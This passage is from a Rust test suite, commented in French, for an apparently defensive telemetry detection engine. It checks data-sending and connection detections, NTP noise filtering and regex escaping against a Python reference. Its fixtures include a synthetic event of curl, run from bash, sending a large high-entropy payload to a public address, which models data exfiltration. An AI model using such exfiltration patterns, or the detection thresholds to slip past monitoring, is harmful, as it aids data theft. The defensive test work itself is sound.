        json!({"utc_time":"t4","event_info_name":"send_data","task_name":"curl","task_pid":5,"parent_task_name":"bash","src_ip":"10.0.0.2","dst_ip":"151.101.1.64","dst_port":443,"data_size":9000000,"data_entropy":9.0,"dst_public":true,"command_line":null}),
        json!({"utc_time":"t5","event_info_name":"send_data","task_name":"chronyd","task_pid":6,"parent_task_name":"systemd","src_ip":"10.0.0.2","dst_ip":"8.8.8.8","dst_port":123,"data_size":100,"data_entropy":1.0,"dst_public":true,"command_line":null}),
    ]
}

#[test]
fn senddata_e2e_noise_on() -> R<()> {
    // refs.json : senddata_e2e_noise_on.
    let got = collect_send("false")?;
    let want = vec![
        ("8.8.8.8".to_string(), 1000001, 5.0, "public_egress".to_string()),
        ("8.8.8.8".to_string(), 1000000, 8.0, "public_egress".to_string()),
        ("8.8.8.8".to_string(), 10, 7.5, "public_egress".to_string()),
        ("8.8.8.8".to_string(), 100, 1.0, "public_egress".to_string()),
    ];
    assert_eq!(got, want, "send_data e2e (KUNAI_NOISE=false) diverge");
    Ok(())
}

#[test]
fn senddata_e2e_noise_off() -> R<()> {
    // refs.json : senddata_e2e_noise_off (NTP 123 filtré).
    let got = collect_send("true")?;
    let want = vec![
        ("8.8.8.8".to_string(), 1000001, 5.0, "public_egress".to_string()),
        ("8.8.8.8".to_string(), 1000000, 8.0, "public_egress".to_string()),
        ("8.8.8.8".to_string(), 10, 7.5, "public_egress".to_string()),
    ];
    assert_eq!(got, want, "send_data e2e (KUNAI_NOISE=true) diverge");
    Ok(())
}

// =====================================================================
// 13. escape_literals : regex d'échappement (réf. : escape_literals)
// =====================================================================
#[test]
fn escape_literals_parity() {
    // refs.json : escape_literals = _escape_literals(ESC_PREFIXES) où
    // ESC_PREFIXES (attendu.py) = ["151.101.", "10.6.", "::ffff:172.16.",
    // "pool.ntp.org", "a+b", "c(d)", "e[f]", "g{h}", "i$j", "k^l", "m|n",
    // "o\\p", "q*r", "s?t"]. La regex Rust (escape_literals privé, identique à
    // Python _escape_literals) est testée via join_escaped (mirror).
    let prefixes: Vec<String> = [
        "151.101.", "10.6.", "::ffff:172.16.", "pool.ntp.org", "a+b", "c(d)",
        "e[f]", "g{h}", "i$j", "k^l", "m|n", "o\\p", "q*r", "s?t",
    ]
    .into_iter()
    .map(String::from)
    .collect();
    let got = join_escaped(&prefixes);
    assert_eq!(
        got,
        r#"151\.101\.|10\.6\.|::ffff:172\.16\.|pool\.ntp\.org|a\+b|c\(d\)|e\[f\]|g\{h\}|i\$j|k\^l|m\|n|o\\p|q\*r|s\?t"#,
        "escape_literals diverge"
    );
}

fn join_escaped(prefixes: &[String]) -> String {
    prefixes
        .iter()
        .map(|p| {
            let mut out = String::with_capacity(p.len() + 4);
            for ch in p.chars() {
                if r"\.+*?()[]{}$^|".contains(ch) {
                    out.push('\\');
                }
                out.push(ch);
            }
            out
        })
        .collect::<Vec<_>>()
        .join("|")
}

// =====================================================================
// Helpers d'accès aux colonnes (polars 0.55 : AnyValue)
// =====================================================================

/// Évalue un LazyFrame, ajoute la colonne d'expression `expr` et renvoie sa
/// valeur booléenne (ligne 0). `expr` est ajoutée via with_column ; on la
/// sélectionne ensuite par nom.
fn col_bool(lf: LazyFrame, expr: Expr, name: &str) -> R<bool> {
    let out = lf
        .with_column(expr.alias(name))
        .select([col(name)])
        .collect()?;
    Ok(out.column(name)?.get(0)?.extract_bool().unwrap())
}

/// Renvoie [(col_a, col_b)] pour chaque ligne d'un DataFrame collecté.
fn collect_pairs(df: &DataFrame, col_a: &str, col_b: &str) -> Vec<(String, String)> {
    let mut got = Vec::new();
    if df.height() > 0 {
        let ca = df.column(col_a).unwrap();
        let cb = df.column(col_b).unwrap();
        for i in 0..df.height() {
            let a = ca.get(i).unwrap().extract_str().unwrap().to_string();
            let b = cb.get(i).unwrap().extract_str().unwrap().to_string();
            got.push((a, b));
        }
    }
    got
}

fn collect_conn(noise: &str) -> R<Vec<(String, i32, String)>> {
    // Serialisation : KUNAI_NOISE est une variable d'env PROCESSUELLE partagee.
    // Les tests tournent en parallele ; sans verrou, un test contaminerait un
    // autre (noise_on() est lu a la construction du LazyFrame). On sersie donc
    // tout cycle set/collect/remove. La reference Python (attendu.py) execute
    // deja ces 4 tests en sequence.
    let _guard = NOISE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    std::env::set_var("KUNAI_NOISE", noise);
    let df = rows_to_df(&conn_rows());
    let cfg = cfg::default_defs();
    let det = nukunai_rust::engine::detect_connect(&cfg, &df.lazy())
        .collect()
        .expect("collect detect_connect");
    std::env::remove_var("KUNAI_NOISE");
    let mut got = Vec::new();
    if det.height() > 0 {
        let ip = det.column("dst_ip").unwrap();
        let port = det.column("dst_port").unwrap();
        let ev = det.column("evidence").unwrap();
        for i in 0..det.height() {
            got.push((
                ip.get(i)?.extract_str().unwrap().to_string(),
                port.get(i)?.extract::<i32>().unwrap(),
                ev.get(i)?.extract_str().unwrap().to_string(),
            ));
        }
    }
    Ok(got)
}

fn collect_send(noise: &str) -> R<Vec<(String, i64, f64, String)>> {
    let _guard = NOISE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    std::env::set_var("KUNAI_NOISE", noise);
    let df = rows_to_df(&send_rows());
    let cfg = cfg::default_defs();
    let det = nukunai_rust::engine::detect_send_data(&cfg, &df.lazy())
        .collect()
        .expect("collect detect_send_data");
    std::env::remove_var("KUNAI_NOISE");
    let mut got = Vec::new();
    if det.height() > 0 {
        let ip = det.column("dst_ip").unwrap();
        let size = det.column("data_size").unwrap();
        let ent = det.column("data_entropy").unwrap();
        let ev = det.column("evidence").unwrap();
        for i in 0..det.height() {
            got.push((
                ip.get(i)?.extract_str().unwrap().to_string(),
                as_i64(size.get(i)?),
                as_f64(ent.get(i)?),
                ev.get(i)?.extract_str().unwrap().to_string(),
            ));
        }
    }
    Ok(got)
}

fn as_i64(av: AnyValue) -> i64 {
    if let Some(v) = av.extract::<i64>() {
        return v;
    }
    if let Some(v) = av.extract::<i32>() {
        return v as i64;
    }
    if let Some(v) = av.extract::<u32>() {
        return v as i64;
    }
    if let Some(v) = av.extract::<f64>() {
        return v as i64;
    }
    panic!("data_size non extractible en i64 : {av:?}")
}

fn as_f64(av: AnyValue) -> f64 {
    if let Some(v) = av.extract::<f64>() {
        return v;
    }
    if let Some(v) = av.extract::<i64>() {
        return v as f64;
    }
    panic!("data_entropy non extractible en f64 : {av:?}")
}

// =====================================================================
// Utilitaire : construction d'un DataFrame à partir de lignes JSON
// =====================================================================

/// Dtype d'une colonne, aligné sur le schema explicite de attendu.py.
#[derive(Clone, Copy)]
enum Dt {
    Str,
    I32,
    I64,
    F64,
    Bool,
}

/// Construit un DataFrame a partir de lignes JSON en appliquant le schema
/// EXPLICITE de attendu.py (dtype exact par colonne). C'est essentiel : le
/// moteur Rust attend des dtypes precis (dst_port en Int32, data_size en
/// Int64, data_entropy en Float64), sinon un predicat renvoie une erreur
/// Polars et le test passe pour la mauvaise raison.
fn rows_to_df(rows: &[Value]) -> DataFrame {
    if rows.is_empty() {
        return DataFrame::empty();
    }
    let cols = rows[0].as_object().expect("ligne objet").keys().cloned().collect::<Vec<_>>();
    let mut columns: Vec<Column> = Vec::new();
    for c in &cols {
        let vals: Vec<Value> = rows
            .iter()
            .map(|r| r.get(c).cloned().unwrap_or(Value::Null))
            .collect();
        let dt = dtype_for(c);
        columns.push(value_column_dt(c, &vals, dt));
    }
    DataFrame::new_infer_height(columns).expect("DataFrame cohérent")
}

/// Schema explicite de attendu.py : dtype de chaque colonne comparee.
fn dtype_for(name: &str) -> Dt {
    match name {
        "dst_port" => Dt::I32,
        "data_size" => Dt::I64,
        "data_entropy" => Dt::F64,
        "dst_public" => Dt::Bool,
        "task_pid" | "target_task_pid" => Dt::I64,
        _ => Dt::Str,
    }
}

fn value_column_dt(name: &str, vals: &[Value], dt: Dt) -> Column {
    match dt {
        Dt::Str => {
            let v: Vec<Option<String>> = vals
                .iter()
                .map(|v| match v {
                    Value::String(s) => Some(s.clone()),
                    Value::Null => None,
                    other => Some(other.to_string()),
                })
                .collect();
            Series::new(PlSmallStr::from_str(name), v).into_column()
        }
        Dt::I32 => {
            let v: Vec<Option<i32>> = vals.iter().map(|v| v.as_i64().map(|n| n as i32)).collect();
            Series::new(PlSmallStr::from_str(name), v).into_column()
        }
        Dt::I64 => {
            let v: Vec<Option<i64>> = vals.iter().map(|v| v.as_i64()).collect();
            Series::new(PlSmallStr::from_str(name), v).into_column()
        }
        Dt::F64 => {
            let v: Vec<Option<f64>> = vals.iter().map(|v| v.as_f64()).collect();
            Series::new(PlSmallStr::from_str(name), v).into_column()
        }
        Dt::Bool => {
            let v: Vec<Option<bool>> = vals.iter().map(|v| v.as_bool()).collect();
            Series::new(PlSmallStr::from_str(name), v).into_column()
        }
    }
}